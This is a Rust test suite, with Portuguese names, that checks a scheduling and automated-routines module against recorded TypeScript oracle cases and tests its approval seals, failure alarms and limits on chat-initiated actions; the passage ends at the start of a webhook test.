//! Suíte de equivalência TS N/N (66/66 oráculos gravados em Node 22: 39 agendados + 27 rotinas_so)
//! e cobertura comportamental das 4 suítes de referência (`agendados`, `rotinas-so`,
//! `rotinas-gatilho`, `fase0a-rotinas`).

use std::fs;
use std::path::PathBuf;
use std::sync::atomic::{AtomicI64, Ordering};
use std::sync::{Arc, Mutex};

use nucleo_agenda::agendados::{
    AvisoSinoAgenda, ConversaAgenda, EntradaAgendarChat, EntradaCriarAgendado,
    EntradaMudarAgendado, FutAgenda, HostAgendados, OpcoesMandarAgendado, PedidoItemAgenda,
    PessoaAgenda, ResultadoMandarAgendado, ServicoAgendados, data_hora_brt, dias_validos,
    proxima_vez, rotulo_dias, rotulo_repete,
};
use nucleo_agenda::rotina_aprovacao::{
    ChaveAprovacao, DadosExecRotina, OpcoesChaveAprovacao, RotinaAprovavel,
    abrir_chave_de_aprovacao, aprovar_agora, conferir_aprovacao, hash_exec, hash_prompt,
    pendencias_de, usa_shell,
};
use nucleo_agenda::rotinas_so::{
    CODIGO_SEM_APROVACAO, EntradaAprovarRotina, EntradaCriarRotina, EntradaImportarLote,
    EntradaRotinasChat, HostRotinasSo, ItemCatalogoRotina, ReciboRotina, RotinaLinha,
    ServicoRotinasSo, dados_do_webhook, hash_revisao_de, legenda_agenda, nome_do_webhook,
};
use nucleo_arquivos_eventos::eventos::{OrigemEvento, ServicoEventos};
use nucleo_fundacao::esquema::{ConjuntoBancos, abrir_conjunto_bancos};
use nucleo_fundacao::recusa::Recusa;
use serde_json::{Map, Value, json};

type Res = Result<(), Box<dyn std::error::Error>>;

fn pasta_oraculos() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("..")
        .join("oraculos")
}

fn ler_casos(nome: &str) -> Result<Vec<Value>, Box<dyn std::error::Error>> {
    let raw = fs::read_to_string(pasta_oraculos().join(nome))?;
    let mut casos = Vec::new();
    for linha in raw.lines() {
        let t = linha.trim();
        if !t.is_empty() {
            casos.push(serde_json::from_str(t)?);
        }
    }
    Ok(casos)
}

fn decodificar_hex_32(hex: &str) -> Result<[u8; 32], Box<dyn std::error::Error>> {
    if hex.len() != 64 {
        return Err("hex 32 bytes inválido".into());
    }
    let mut out = [0u8; 32];
    for (i, slot) in out.iter_mut().enumerate() {
        let par = &hex[i * 2..i * 2 + 2];
        *slot = u8::from_str_radix(par, 16)?;
    }
    Ok(out)
}

fn pessoa_tela(email: &str, nome: &str, usuario: &str) -> PessoaAgenda {
    PessoaAgenda {
        email: email.to_owned(),
        nome: nome.to_owned(),
        via: "tela".to_owned(),
        usuario: usuario.to_owned(),
        eh_ponte: false,
    }
}

fn pessoa_servidor(email: &str, nome: &str, usuario: &str) -> PessoaAgenda {
    PessoaAgenda {
        email: email.to_owned(),
        nome: nome.to_owned(),
        via: "servidor".to_owned(),
        usuario: usuario.to_owned(),
        eh_ponte: false,
    }
}

fn conv_padrao(id: i64, email: &str, titulo: &str, area_trabalho: &str) -> ConversaAgenda {
    ConversaAgenda {
        id,
        email: email.to_owned(),
        estado: "parada".to_owned(),
        titulo: titulo.to_owned(),
        area: String::new(),
        area_trabalho: area_trabalho.to_owned(),
        funcionario_id: None,
        agente: "claude".to_owned(),
        sessao: Some("sessao-1".to_owned()),
        cwd: "/tmp".to_owned(),
        orquestrada: true,
    }
}

#[derive(Default)]
struct HostMock {
    seq_item: AtomicI64,
    itens: Mutex<Vec<PedidoItemAgenda>>,
    avisos: Mutex<Vec<AvisoSinoAgenda>>,
    raiz_area: Mutex<String>,
    rejeitar_modelo: Mutex<Option<String>>,
}

impl HostMock {
    fn com_raiz(raiz: impl Into<String>) -> Arc<Self> {
        Arc::new(Self {
            seq_item: AtomicI64::new(100),
            itens: Mutex::new(Vec::new()),
            avisos: Mutex::new(Vec::new()),
            raiz_area: Mutex::new(raiz.into()),
            rejeitar_modelo: Mutex::new(None),
        })
    }

    fn itens_criados(&self) -> Vec<PedidoItemAgenda> {
        self.itens.lock().map(|g| g.clone()).unwrap_or_default()
    }

    fn avisos_emitidos(&self) -> Vec<AvisoSinoAgenda> {
        self.avisos.lock().map(|g| g.clone()).unwrap_or_default()
    }
}

impl HostAgendados for HostMock {
    fn criar_item<'a>(
        &'a self,
        _pessoa: &'a PessoaAgenda,
        pedido: PedidoItemAgenda,
    ) -> FutAgenda<'a, (i64, String)> {
        let id = self.seq_item.fetch_add(1, Ordering::SeqCst);
        if let Ok(mut g) = self.itens.lock() {
            g.push(pedido);
        }
        Box::pin(async move { Ok((id, format!("Item #{id}"))) })
    }

    fn conferir_tarefa<'a>(
        &'a self,
        _usuario: &'a str,
        modelo: &'a str,
        _esforco: &'a str,
    ) -> FutAgenda<'a, ()> {
        let rej = self.rejeitar_modelo.lock().ok().and_then(|g| g.clone());
        let modelo_s = modelo.to_owned();
        Box::pin(async move {
            if let Some(m) = rej
                && m == modelo_s
            {
                return Err(Recusa::entrada_invalida(format!(
                    "Modelo {modelo_s} indisponível."
                )));
            }
            Ok(())
        })
    }

    fn avisar_sino(&self, aviso: AvisoSinoAgenda) {
        if let Ok(mut g) = self.avisos.lock() {
            g.push(aviso);
        }
    }
}

impl HostRotinasSo for HostMock {
    fn criar_item<'a>(
        &'a self,
        pessoa: &'a PessoaAgenda,
        pedido: PedidoItemAgenda,
    ) -> FutAgenda<'a, (i64, String)> {
        HostAgendados::criar_item(self, pessoa, pedido)
    }

    fn conferir_tarefa<'a>(
        &'a self,
        usuario: &'a str,
        modelo: &'a str,
        esforco: &'a str,
    ) -> FutAgenda<'a, ()> {
        HostAgendados::conferir_tarefa(self, usuario, modelo, esforco)
    }

    fn pasta_da_area(&self, _area: &str) -> String {
        self.raiz_area
            .lock()
            .map(|g| g.clone())
            .unwrap_or_else(|_| "/srv/nucleo/areas/trabalho".to_owned())
    }

    fn avisar_sino(&self, aviso: AvisoSinoAgenda) {
        HostAgendados::avisar_sino(self, aviso);
    }
}

async fn criar_ambiente(
    nome: &str,
) -> Result<(tempfile::TempDir, ConjuntoBancos, Arc<HostMock>), Box<dyn std::error::Error>> {
    let tmp = tempfile::Builder::new().prefix(nome).tempdir()?;
    let bancos = abrir_conjunto_bancos(tmp.path()).await?;
    let area = tmp.path().join("area");
    fs::create_dir_all(&area)?;
    let host = HostMock::com_raiz(area.to_string_lossy().to_string());
    Ok((tmp, bancos, host))
}

async fn inserir_pessoa(bancos: &ConjuntoBancos, email: &str, nome: &str, usuario: &str) -> Res {
    sqlx::query(
        "INSERT OR REPLACE INTO pessoas (email, nome, usuario, criado_em, visto_em) VALUES (?, ?, ?, 1000, 1000)",
    )
    .bind(email)
    .bind(nome)
    .bind(usuario)
    .execute(&bancos.nucleo.pool)
    .await?;
    Ok(())
}

async fn inserir_conversa(
    bancos: &ConjuntoBancos,
    id: i64,
    email: &str,
    titulo: &str,
    area_trabalho: &str,
    estado: &str,
) -> Res {
    sqlx::query(
        "INSERT INTO conversas \
         (id, email, titulo, agente, sessao, cwd, estado, area_trabalho, orquestrada, criado_em, atualizado_em) \
         VALUES (?, ?, ?, 'claude', 'sessao-1', '/tmp', ?, ?, 1, 1000, 1000)",
    )
    .bind(id)
    .bind(email)
    .bind(titulo)
    .bind(estado)
    .bind(area_trabalho)
    .execute(&bancos.nucleo.pool)
    .await?;
    Ok(())
}

async fn inserir_funcionario(bancos: &ConjuntoBancos, id: i64, slug: &str, nome: &str) -> Res {
    sqlx::query(
        "INSERT INTO funcionarios (id, slug, nome, papel, criado_em, atualizado_em) \
         VALUES (?, ?, ?, 'especialista', 1000, 1000)",
    )
    .bind(id)
    .bind(slug)
    .bind(nome)
    .execute(&bancos.nucleo.pool)
    .await?;
    Ok(())
}

// ── 1. Oráculos TS N/N (39/39 agendados + 27/27 rotinas_so = 66/66) ──────────────────────────

#[test]
fn oraculos_ts_agendados_39_de_39() -> Res {
    let casos = ler_casos("agendados.cases.jsonl")?;
    assert_eq!(casos.len(), 39);
    for (idx, c) in casos.iter().enumerate() {
        let op = c["op"].as_str().ok_or("op ausente")?;
        match op {
            "rotulo_repete" => {
                let min = c["min"].as_i64().ok_or("min")?;
                let esp = c["out"].as_str().ok_or("out")?;
                assert_eq!(rotulo_repete(min), esp, "caso {idx}");
            }
            "dias_validos" => {
                let d = c["d"].as_str().ok_or("d")?;
                let esp = c["out"].as_bool().ok_or("out")?;
                assert_eq!(dias_validos(d), esp, "caso {idx}");
            }
            "rotulo_dias" => {
                let d = c["d"].as_str().ok_or("d")?;
                let esp = c["out"].as_str().ok_or("out")?;
                assert_eq!(rotulo_dias(d), esp, "caso {idx}");
            }
            "data_hora" => {
                let ms = c["ms"].as_i64().ok_or("ms")?;
                let esp = c["out"].as_str().ok_or("out")?;
                assert_eq!(data_hora_brt(ms), esp, "caso {idx}");
            }
            "proxima_vez" => {
                let quando = c["quando"].as_i64().ok_or("quando")?;
                let rep = c["repetirMin"].as_i64().ok_or("repetirMin")?;
                let t = c["t"].as_i64().ok_or("t")?;
                let dias = c["dias"].as_str().ok_or("dias")?;
                let esp = c["out"].as_i64().ok_or("out")?;
                assert_eq!(proxima_vez(quando, rep, t, dias), esp, "caso {idx}");
            }
            other => return Err(format!("op desconhecida: {other}").into()),
        }
    }
    Ok(())
}

#[test]
fn oraculos_ts_rotinas_so_27_de_27() -> Res {
    let casos = ler_casos("rotinas_so.cases.jsonl")?;
    assert_eq!(casos.len(), 27);
    for (idx, c) in casos.iter().enumerate() {
        let op = c["op"].as_str().ok_or("op ausente")?;
        match op {
            "hash_exec_e_usa_shell" => {
                let e = &c["entrada"];
                let d = DadosExecRotina {
                    modo: e["modo"].as_str().ok_or("modo")?,
                    comando: e["comando"].as_str().ok_or("comando")?,
                    gate_cmd: e["gateCmd"].as_str().ok_or("gateCmd")?,
                    cwd: e["cwd"].as_str().ok_or("cwd")?,
                    area_raiz: e["areaRaiz"].as_str().ok_or("areaRaiz")?,
                    executar_em: e["executarEm"].as_str().ok_or("executarEm")?,
                    no_desktop_slug: e["noDesktopSlug"].as_str().ok_or("noDesktopSlug")?,
                };
                assert_eq!(
                    hash_exec(&d),
                    c["hash_exec"].as_str().ok_or("hash_exec")?,
                    "caso {idx}"
                );
                assert_eq!(
                    usa_shell(d.modo, d.gate_cmd),
                    c["usa_shell"].as_bool().ok_or("usa_shell")?,
                    "caso {idx}"
                );
            }
            "hash_prompt" => {
                let p = c["prompt"].as_str().ok_or("prompt")?;
                assert_eq!(
                    hash_prompt(p),
                    c["out"].as_str().ok_or("out")?,
                    "caso {idx}"
                );
            }
            "aprovacao_selo" => {
                let bytes = decodificar_hex_32(c["chave_hex"].as_str().ok_or("chave_hex")?)?;
                let chave = ChaveAprovacao::de_bytes(bytes);
                let area = c["area_raiz"].as_str().ok_or("area_raiz")?;
                let r = &c["rotina"];
                let por = c["por"].as_str().ok_or("por")?;
                let em = c["em"].as_i64().ok_or("em")?;
                let ra = RotinaAprovavel {
                    id: r["id"].as_i64().ok_or("id")?,
                    email: r["email"].as_str().ok_or("email")?,
                    modo: r["modo"].as_str().ok_or("modo")?,
                    comando: r["comando"].as_str().ok_or("comando")?,
                    gate_cmd: r["gateCmd"].as_str().ok_or("gateCmd")?,
                    cwd: r["cwd"].as_str().ok_or("cwd")?,
                    prompt: r["prompt"].as_str().ok_or("prompt")?,
                    executar_em: r["executarEm"].as_str().ok_or("executarEm")?,
                    no_desktop_slug: r["noDesktopSlug"].as_str().ok_or("noDesktopSlug")?,
                    aprov_exec: "",
                    aprov_prompt: "",
                    aprov_selo: "",
                };
                let selo = aprovar_agora(&chave, &ra, area, por, em);
                assert_eq!(
                    selo.aprov_exec,
                    c["aprov"]["aprovExec"].as_str().ok_or("ae")?
                );
                assert_eq!(
                    selo.aprov_prompt,
                    c["aprov"]["aprovPrompt"].as_str().ok_or("ap")?
                );
                assert_eq!(
                    selo.aprov_selo,
                    c["aprov"]["aprovSelo"].as_str().ok_or("as")?
                );
                assert_eq!(selo.aprov_em, em);
                assert_eq!(selo.aprov_por, por);
                assert!(!selo.aprov_legado);

                let com_selo = RotinaAprovavel {
                    aprov_exec: &selo.aprov_exec,
                    aprov_prompt: &selo.aprov_prompt,
                    aprov_selo: &selo.aprov_selo,
                    ..ra
                };
                let st = conferir_aprovacao(&chave, &com_selo, area);
                assert!(st.selo && st.exec && st.prompt);
                assert!(pendencias_de(&chave, &com_selo, area).is_empty());

                let gate_alt = RotinaAprovavel {
                    gate_cmd: "node outro.mjs",
                    ..com_selo
                };
                let st_g = conferir_aprovacao(&chave, &gate_alt, area);
                assert!(st_g.selo && !st_g.exec && st_g.prompt);
                assert_eq!(pendencias_de(&chave, &gate_alt, area), vec!["shell"]);

                let prompt_alt = RotinaAprovavel {
                    prompt: "Prompt trocado fora da tela",
                    ..com_selo
                };
                let st_p = conferir_aprovacao(&chave, &prompt_alt, area);
                assert!(st_p.selo && st_p.exec && !st_p.prompt);
                assert_eq!(pendencias_de(&chave, &prompt_alt, area), vec!["prompt"]);

                let outra = RotinaAprovavel { id: 18, ..com_selo };
                let st_o = conferir_aprovacao(&chave, &outra, area);
                assert!(!st_o.selo && !st_o.exec && !st_o.prompt);
            }
            "hash_revisao" => {
                let r = &c["rotina"];
                let area = c["area_raiz"].as_str().ok_or("area_raiz")?;
                let prop =
                    c["prop_tipo"]
                        .as_str()
                        .map(|t| nucleo_agenda::rotinas_so::PropostaRotina {
                            tipo: t.to_owned(),
                            em: 0,
                            por: String::new(),
                            conversa_id: None,
                            nota: String::new(),
                            catalogo: false,
                            campos: None,
                        });
                let linha = RotinaLinha {
                    id: r["id"].as_i64().ok_or("id")?,
                    email: String::new(),
                    slug: r["slug"].as_str().ok_or("slug")?.to_owned(),
                    nome: r["nome"].as_str().ok_or("nome")?.to_owned(),
                    descricao: r["descricao"].as_str().ok_or("descricao")?.to_owned(),
                    grupo: r["grupo"].as_str().ok_or("grupo")?.to_owned(),
                    modo: r["modo"].as_str().ok_or("modo")?.to_owned(),
                    cron: r["cron"].as_str().ok_or("cron")?.to_owned(),
                    fuso: r["fuso"].as_str().ok_or("fuso")?.to_owned(),
                    ligada: false,
                    teto_min: r["tetoMin"].as_i64().ok_or("tetoMin")?,
                    cwd: r["cwd"].as_str().ok_or("cwd")?.to_owned(),
                    comando: r["comando"].as_str().ok_or("comando")?.to_owned(),
                    gate_cmd: r["gateCmd"].as_str().ok_or("gateCmd")?.to_owned(),
                    prompt: r["prompt"].as_str().ok_or("prompt")?.to_owned(),
                    funcionario_id: r["funcionarioId"].as_i64(),
                    area_trabalho: String::new(),
                    conversa_id: None,
                    item_id: None,
                    proxima_em: None,
                    rodando_desde: None,
                    execucao_atual: String::new(),
                    ultimo_inicio: None,
                    ultimo_fim: None,
                    ultimo_estado: String::new(),
                    ultimo_codigo: None,
                    ultimo_resumo: String::new(),
                    falhas_seguidas: 0,
                    alarme_ativo: false,
                    total_execucoes: 0,
                    total_falhas: 0,
                    total_vazias: 0,
                    gatilho_evento: String::new(),
                    gatilho_filtro: "{}".to_owned(),
                    gatilho_espera_min: 0,
                    webhook_hash: String::new(),
                    webhook_dica: String::new(),
                    gatilho_pendente: String::new(),
                    ultimo_gatilho_em: None,
                    total_gatilhos: 0,
                    total_juntados: 0,
                    modelo: r["modelo"].as_str().ok_or("modelo")?.to_owned(),
                    esforco: r["esforco"].as_str().ok_or("esforco")?.to_owned(),
                    aprov_exec: String::new(),
                    aprov_prompt: String::new(),
                    aprov_selo: String::new(),
                    aprov_em: None,
                    aprov_por: String::new(),
                    aprov_legado: false,
                    gatilho_via: "pessoa".to_owned(),
                    executar_em: r["executarEm"].as_str().ok_or("executarEm")?.to_owned(),
                    no_desktop_slug: r["noDesktopSlug"]
                        .as_str()
                        .ok_or("noDesktopSlug")?
                        .to_owned(),
                    proposta: String::new(),
                    criado_em: 0,
                    atualizado_em: 0,
                };
                assert_eq!(
                    hash_revisao_de(&linha, area, prop.as_ref()),
                    c["out"].as_str().ok_or("out")?,
                    "caso {idx}"
                );
            }
            "legenda_agenda" => {
                let e = &c["entrada"];
                let out = legenda_agenda(
                    e["cron"].as_str().ok_or("cron")?,
                    e["fuso"].as_str().ok_or("fuso")?,
                    e["gatilhoEvento"].as_str().ok_or("gatilhoEvento")?,
                    e["gatilhoFiltro"].as_str().ok_or("gatilhoFiltro")?,
                    !e["webhookHash"].as_str().ok_or("webhookHash")?.is_empty(),
                );
                assert_eq!(out, c["out"].as_str().ok_or("out")?, "caso {idx}");
            }
            "dados_webhook" => {
                let txt = c["texto"].as_str().ok_or("texto")?;
                let tipo = c["tipo"].as_str().ok_or("tipo")?;
                let got = Value::Object(dados_do_webhook(txt, tipo));
                assert_eq!(got, c["out"], "caso {idx}");
            }
            "nome_webhook" => {
                let slug = c["slug"].as_str().ok_or("slug")?;
                assert_eq!(
                    nome_do_webhook(slug),
                    c["out"].as_str().ok_or("out")?,
                    "caso {idx}"
                );
            }
            other => return Err(format!("op desconhecida: {other}").into()),
        }
    }
    Ok(())
}

// ── 2. Equivalência comportamental: agendados.test.ts ───────────────────────────────────────

#[tokio::test]
async fn agendados_ciclo_caixa_conversa_e_chat() -> Res {
    let (_tmp, bancos, host) = criar_ambiente("agendados-ciclo").await?;
    let email = "dona@exemplo.com";
    inserir_pessoa(&bancos, email, "Dona", "dona").await?;
    inserir_conversa(&bancos, 10, email, "Frente 1", "trabalho", "parada").await?;
    let p_tela = pessoa_tela(email, "Dona", "dona");
    let conv10 = conv_padrao(10, email, "Frente 1", "trabalho");

    let svc = ServicoAgendados::novo(
        bancos.nucleo.pool.clone(),
        bancos.eventos.pool.clone(),
        host.clone(),
    );
    let t0 = 1_800_000_000_000i64;

    // 1) Agendamento na Caixa recorrente + despacho + fixar conversa
    let ag_id = svc
        .agendar_pela_tela(
            &p_tela,
            &EntradaCriarAgendado {
                texto: "Conferir vendas do dia".to_owned(),
                quando: Some(t0 + 60_000),
                repetir: Some(120),
                area_trabalho: Some("trabalho".to_owned()),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    let ag = svc.um_agendado(email, ag_id).await?;
    assert_eq!(ag.estado, "agendado");
    assert_eq!(ag.repetir, 120);
    assert!(!ag.de_agente);

    let res_disparo = svc
        .mandar_agendado(&p_tela, ag_id, OpcoesMandarAgendado::default(), t0 + 60_000)
        .await?;
    let item_criado = match res_disparo {
        ResultadoMandarAgendado::Caixa { item, de_agente } => {
            assert_eq!(item, 100);
            assert!(!de_agente);
            item
        }
        other => return Err(format!("esperava Caixa, veio {other:?}").into()),
    };
    let ag_pos = svc.um_agendado(email, ag_id).await?;
    assert_eq!(ag_pos.vezes, 1);
    assert_eq!(ag_pos.estado, "agendado");
    assert!(ag_pos.quando > t0 + 60_000);
    assert_eq!(svc.fixar(item_criado, 10, t0 + 61_000).await?, 1);
    assert_eq!(svc.um_agendado(email, ag_id).await?.conversa_id, Some(10));

    // 2) Agendamento pelo chat (de_agente = true): respeita limites e dias
    let r_chat = svc
        .agendar_pelo_chat(
            &p_tela,
            &conv10,
            &EntradaAgendarChat {
                texto: Some("Lembrar de revisar \"entrega\" amanhã".to_owned()),
                em: Some("2h".to_owned()),
                repetir: Some("dia".to_owned()),
                dias: Some("uteis".to_owned()),
                ..Default::default()
            },
            t0,
        )
        .await?;
    assert!(r_chat.agendado > 0);
    let ag_chat = svc.um_agendado(email, r_chat.agendado).await?;
    assert!(ag_chat.de_agente);
    assert_eq!(ag_chat.origem, "agente");
    assert_eq!(ag_chat.dias_semana, "12345");

    // Chat não pode cancelar agendado criado pela pessoa pela tela (403)
    let err_chat_cancela = svc
        .agendar_pelo_chat(
            &p_tela,
            &conv10,
            &EntradaAgendarChat {
                cancelar: Some(ag_id),
                ..Default::default()
            },
            t0 + 70_000,
        )
        .await
        .err()
        .ok_or("esperava 403 ao agente tentar cancelar agendado da pessoa")?;
    assert_eq!(err_chat_cancela.status, 403);

    // so_pessoa recusa disparar agendado do agente com 422
    let err_so_pessoa = svc
        .mandar_agendado(
            &p_tela,
            ag_chat.id,
            OpcoesMandarAgendado {
                agora: true,
                forcar: false,
                so_pessoa: true,
            },
            t0 + 70_000,
        )
        .await
        .err()
        .ok_or("esperava 422 com so_pessoa")?;
    assert_eq!(err_so_pessoa.status, 422);

    // 3) Despacho pra conversa -> mandando -> agendado_voltou -> reenvio -> agendado_mandado -> confirmar_chegada
    let ag_conv_id = svc
        .agendar_pela_tela(
            &p_tela,
            &EntradaCriarAgendado {
                texto: "Cobrar revisão".to_owned(),
                quando: Some(t0 + 120_000),
                conversa: Some(10),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    let r_conv = svc
        .mandar_agendado(
            &p_tela,
            ag_conv_id,
            OpcoesMandarAgendado {
                agora: true,
                ..Default::default()
            },
            t0 + 10_000,
        )
        .await?;
    assert!(matches!(r_conv, ResultadoMandarAgendado::Abrir { .. }));
    assert_eq!(svc.um_agendado(email, ag_conv_id).await?.estado, "mandando");
    svc.agendado_voltou(&p_tela, ag_conv_id, t0 + 11_000)
        .await?;
    assert_eq!(svc.um_agendado(email, ag_conv_id).await?.estado, "agendado");

    let _ = svc
        .mandar_agendado(
            &p_tela,
            ag_conv_id,
            OpcoesMandarAgendado {
                agora: true,
                ..Default::default()
            },
            t0 + 12_000,
        )
        .await?;
    assert!(
        !svc.confirmar_chegada(email, ag_conv_id, 10, t0 + 13_000)
            .await?
    );
    assert!(
        svc.confirmar_chegada(email, ag_conv_id, 10, t0 + 45_000)
            .await?
    );
    assert_eq!(svc.um_agendado(email, ag_conv_id).await?.estado, "mandado");

    // por_conversa prioriza o mais próximo da conversa
    let mapa = svc.por_conversa(email).await?;
    assert!(mapa.contains_key(&10));

    // mudar_agendado atualiza horário e repetição
    svc.mudar_agendado(
        &p_tela,
        ag_id,
        &EntradaMudarAgendado {
            quando: Some(t0 + 500_000),
            repetir: Some(1440),
            dias: Some("12345".to_owned()),
            ..Default::default()
        },
        t0 + 15_000,
    )
    .await?;
    let mudado = svc.um_agendado(email, ag_id).await?;
    assert_eq!(mudado.repetir, 1440);
    assert_eq!(mudado.dias_semana, "12345");
    Ok(())
}

// ── 3. Equivalência comportamental: rotinas-so + gatilho + fase0a-rotinas ───────────────────

#[tokio::test]
async fn rotinas_so_agente_gate_vigia_e_chat() -> Res {
    let (tmp, bancos, host) = criar_ambiente("rotinas-agente").await?;
    let email = "dona@exemplo.com";
    inserir_pessoa(&bancos, email, "Dona", "dona").await?;
    inserir_funcionario(&bancos, 7, "fiscal", "Fiscal").await?;
    let p_tela = pessoa_tela(email, "Dona", "dona");

    let ev_svc = Arc::new(ServicoEventos::novo(
        bancos.nucleo.pool.clone(),
        bancos.eventos.pool.clone(),
    ));
    let svc = ServicoRotinasSo::novo(
        bancos.nucleo.pool.clone(),
        bancos.eventos.pool.clone(),
        Some(ev_svc),
        tmp.path().join("dados"),
        OpcoesChaveAprovacao::default(),
        host.clone(),
    );
    let t0 = 1_800_000_000_000i64;

    // 1) Agente sem gate: entrega direto
    let (id_ag, _, _, _) = svc
        .criar(
            &p_tela,
            &EntradaCriarRotina {
                slug: Some("so-agente-direto".to_owned()),
                nome: "Agente Direto".to_owned(),
                modo: "agente".to_owned(),
                cron: "0 12 * * *".to_owned(),
                fuso: Some("UTC".to_owned()),
                prompt: "Revise as entregas pendentes.".to_owned(),
                funcionario_id: Some(7),
                ligada: Some(true),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    let disp = svc.disparar_manual(&p_tela, id_ag, t0 + 1_000).await?;
    assert_eq!(disp.via, "agente_direto");
    assert_eq!(host.itens_criados().len(), 1);
    assert_eq!(host.itens_criados()[0].autoridade, "pessoa");

    // 2) Agente com gate: recibo vazia não cria item; recibo com saida abre agente com <gate-saida>
    let (id_gate, _, _, _) = svc
        .criar(
            &p_tela,
            &EntradaCriarRotina {
                slug: Some("so-com-gate".to_owned()),
                nome: "Agente Gate".to_owned(),
                modo: "agente".to_owned(),
                cron: "*/30 * * * *".to_owned(),
                gate_cmd: "node gate.mjs".to_owned(),
                prompt: "Trate a novidade do gate.".to_owned(),
                funcionario_id: Some(7),
                ligada: Some(true),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    let disp_g = svc.disparar_manual(&p_tela, id_gate, t0 + 2_000).await?;
    assert_eq!(disp_g.via, "roteador");
    svc.importar_recibo(
        &p_tela,
        &ReciboRotina {
            fase: "fim".to_owned(),
            chave: disp_g.chave.clone(),
            rotina_id: id_gate,
            inicio: t0 + 2_000,
            fim: Some(t0 + 2_500),
            estado: Some("vazia".to_owned()),
            codigo: Some(0),
            saida_gate: Some(String::new()),
            cauda_log: Some(String::new()),
        },
        t0 + 2_600,
    )
    .await?;
    assert_eq!(host.itens_criados().len(), 1);
    assert_eq!(svc.uma_rotina(email, id_gate).await?.total_vazias, 1);

    let disp_g2 = svc.disparar_manual(&p_tela, id_gate, t0 + 3_000).await?;
    svc.importar_recibo(
        &p_tela,
        &ReciboRotina {
            fase: "fim".to_owned(),
            chave: disp_g2.chave.clone(),
            rotina_id: id_gate,
            inicio: t0 + 3_000,
            fim: Some(t0 + 3_400),
            estado: Some("abrir_agente".to_owned()),
            codigo: Some(0),
            saida_gate: Some("item=42\nstatus=novo".to_owned()),
            cauda_log: Some("achou novidade".to_owned()),
        },
        t0 + 3_500,
    )
    .await?;
    assert_eq!(host.itens_criados().len(), 2);
    assert!(
        host.itens_criados()[1]
            .texto
            .contains("<gate-saida rotina=\"so-com-gate\">")
    );
    assert!(host.itens_criados()[1].texto.contains("item=42"));

    // 3) Script + vigia (codigosNormais converte falha em ok; falhas reais geram alarme e depois rotina.voltou)
    let area_dir = PathBuf::from(host.pasta_da_area(""));
    fs::create_dir_all(area_dir.join("operacao"))?;
    fs::write(
        area_dir.join("operacao").join("rotinas-vigia.json"),
        r#"{"codigosNormais":{"so-script-vigia":[2]}}"#,
    )?;
    let (id_sc, _, _, _) = svc
        .criar(
            &p_tela,
            &EntradaCriarRotina {
                slug: Some("so-script-vigia".to_owned()),
                nome: "Script Vigia".to_owned(),
                modo: "script".to_owned(),
                cron: "0 9 * * *".to_owned(), // diária => limiar 1 falha
                comando: "node roda.mjs".to_owned(),
                ligada: Some(true),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    let d_cod2 = svc.disparar_manual(&p_tela, id_sc, t0 + 4_000).await?;
    svc.importar_recibo(
        &p_tela,
        &ReciboRotina {
            fase: "fim".to_owned(),
            chave: d_cod2.chave,
            rotina_id: id_sc,
            inicio: t0 + 4_000,
            fim: Some(t0 + 4_100),
            estado: Some("falhou".to_owned()),
            codigo: Some(2),
            saida_gate: None,
            cauda_log: Some("sem itens".to_owned()),
        },
        t0 + 4_200,
    )
    .await?;
    let sc_ok = svc.uma_rotina(email, id_sc).await?;
    assert_eq!(sc_ok.ultimo_estado, "ok");
    assert!(!sc_ok.alarme_ativo);

    let d_fail = svc.disparar_manual(&p_tela, id_sc, t0 + 5_000).await?;
    svc.importar_recibo(
        &p_tela,
        &ReciboRotina {
            fase: "fim".to_owned(),
            chave: d_fail.chave,
            rotina_id: id_sc,
            inicio: t0 + 5_000,
            fim: Some(t0 + 5_200),
            estado: Some("falhou".to_owned()),
            codigo: Some(1),
            saida_gate: None,
            cauda_log: Some("erro fatal".to_owned()),
        },
        t0 + 5_300,
    )
    .await?;
    let sc_fail = svc.uma_rotina(email, id_sc).await?;
    assert!(sc_fail.alarme_ativo);
    assert_eq!(sc_fail.falhas_seguidas, 1);

    let d_back = svc.disparar_manual(&p_tela, id_sc, t0 + 6_000).await?;
    svc.importar_recibo(
        &p_tela,
        &ReciboRotina {
            fase: "fim".to_owned(),
            chave: d_back.chave,
            rotina_id: id_sc,
            inicio: t0 + 6_000,
            fim: Some(t0 + 6_200),
            estado: Some("ok".to_owned()),
            codigo: Some(0),
            saida_gate: None,
            cauda_log: Some("voltou ok".to_owned()),
        },
        t0 + 6_300,
    )
    .await?;
    let sc_back = svc.uma_rotina(email, id_sc).await?;
    assert!(!sc_back.alarme_ativo);
    assert_eq!(sc_back.falhas_seguidas, 0);

    // 4) chamar_pelo_chat: agenda anti-flood (<15 min recusa), agenda válida preserva selo, ligar recusa 403
    let err_flood = svc
        .chamar_pelo_chat(
            &p_tela,
            &EntradaRotinasChat {
                acao: "agenda".to_owned(),
                slug: Some("so-script-vigia".to_owned()),
                cron: Some("*/5 * * * *".to_owned()),
                ..Default::default()
            },
            t0 + 7_000,
        )
        .await
        .err()
        .ok_or("esperava recusa anti-flood < 15 min")?;
    assert_eq!(err_flood.status, 400);

    let selo_antes = svc.uma_rotina(email, id_sc).await?.aprov_selo;
    let ok_ag = svc
        .chamar_pelo_chat(
            &p_tela,
            &EntradaRotinasChat {
                acao: "agenda".to_owned(),
                slug: Some("so-script-vigia".to_owned()),
                cron: Some("*/30 * * * *".to_owned()),
                teto_min: Some(45),
                ..Default::default()
            },
            t0 + 7_500,
        )
        .await?;
    assert!(ok_ag.contains("atualizada"));
    assert_eq!(svc.uma_rotina(email, id_sc).await?.aprov_selo, selo_antes);

    let err_ligar = svc
        .chamar_pelo_chat(
            &p_tela,
            &EntradaRotinasChat {
                acao: "ligar".to_owned(),
                slug: Some("so-script-vigia".to_owned()),
                ..Default::default()
            },
            t0 + 8_000,
        )
        .await
        .err()
        .ok_or("esperava 403 para ligar pelo chat")?;
    assert_eq!(err_ligar.status, 403);

    Ok(())
}

#[tokio::test]
async fn rotinas_gatilho_eventos_coalescencia_e_webhook() -> Res {
    let (tmp, bancos, host) = criar_ambiente("rotinas-gatilho").await?;
    let email = "dona@exemplo.com";
    inserir_pessoa(&bancos, email, "Dona", "dona").await?;
    let p_tela = pessoa_tela(email, "Dona", "dona");

